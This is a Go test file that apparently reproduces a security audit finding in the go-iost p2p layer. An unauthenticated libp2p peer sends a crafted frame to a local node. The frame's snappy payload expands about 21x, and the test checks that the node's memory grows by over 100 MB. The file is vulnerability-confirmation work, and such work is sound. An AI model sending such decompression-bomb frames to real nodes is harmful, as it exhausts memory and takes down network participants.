package p2p

// End-to-end reachability repro for FINDING-02: an unauthenticated libp2p peer
// connects to the node p2p listener, opens an "iostp2p/1.0" stream and sends a
// compressed frame whose snappy payload expands ~21x. The node process RSS must
// grow by the decoded size even though the frame is under maxDataLength.
// Run: GOARCH=arm64 CGO_ENABLED=0 go test -count=1 ./p2p -run TestSnappyDecompressReach -v

import (
	"context"
	"encoding/binary"
	"hash/crc32"
	"testing"
	"time"

	"github.com/iost-official/go-iost/v3/common"
	libp2p "github.com/libp2p/go-libp2p"
	peerlib "github.com/libp2p/go-libp2p/core/peer"
	"github.com/libp2p/go-libp2p/p2p/muxer/yamux"
	"github.com/libp2p/go-libp2p/p2p/security/noise"
	"github.com/libp2p/go-libp2p/p2p/transport/tcp"
)

func TestSnappyDecompressReach(t *testing.T) {
	conf := &common.P2PConfig{
		ListenAddr:   "127.0.0.1:31236",
		ChainID:      1024,
		Version:      1,
		DataPath:     t.TempDir() + "/p2p",
		InboundConn:  20,
		OutboundConn: 10,
		AdminPort:    "31237",
	}
	ns, err := NewNetService(conf)
	if err != nil {
		t.Fatal(err)
	}
	if err := ns.Start(); err != nil {
		t.Fatal(err)
	}
	defer ns.Stop()

	h, err := libp2p.New(
		libp2p.Transport(tcp.NewTCPTransport),
		libp2p.Security(noise.ID, noise.New),
		libp2p.Muxer(yamux.ID, yamux.DefaultTransport),
		libp2p.ListenAddrStrings("/ip4/127.0.0.1/tcp/0"),
	)
	if err != nil {
		t.Fatal(err)
	}
	pid, err := peerlib.Decode(ns.ID())
	if err != nil {
		t.Fatal(err)
	}
	ctx := context.Background()
	if err := h.Connect(ctx, peerlib.AddrInfo{ID: pid, Addrs: ns.LocalAddrs()}); err != nil {
		t.Fatalf("connect: %v", err)
	}
	s, err := h.NewStream(ctx, pid, "iostp2p/1.0")
	if err != nil {
		t.Fatalf("new stream: %v", err)
	}

	payload, outLen := buildSnappyAmp(3330000)
	frame := make([]byte, dataBegin+len(payload))
	binary.BigEndian.PutUint32(frame, 1024)
	binary.BigEndian.PutUint16(frame[messageTypeBegin:messageTypeEnd], uint16(SyncBlockResponse))
	binary.BigEndian.PutUint16(frame[versionBegin:versionEnd], 1)
	binary.BigEndian.PutUint32(frame[dataLengthBegin:dataLengthEnd], uint32(len(payload)))
	binary.BigEndian.PutUint32(frame[dataChecksumBegin:dataChecksumEnd], crc32.ChecksumIEEE(payload))
	binary.BigEndian.PutUint32(frame[reservedBegin:reservedEnd], reservedCompressionFlag)
	copy(frame[dataBegin:], payload)

	r0 := rssMB()
	if _, err := s.Write(frame); err != nil {
		t.Fatalf("write: %v", err)
	}
	time.Sleep(1500 * time.Millisecond)
	r1 := rssMB()
	t.Logf("remote frame=%d B limit=%d declared=%d RSS %.1f -> %.1f MB (+%.1f MB)",
		len(frame), maxDataLength, outLen, r0, r1, r1-r0)
	if r1-r0 < 100 {
		t.Fatalf("RSS growth %.1f MB, expected >100 MB from unauthenticated peer frame", r1-r0)
	}
}
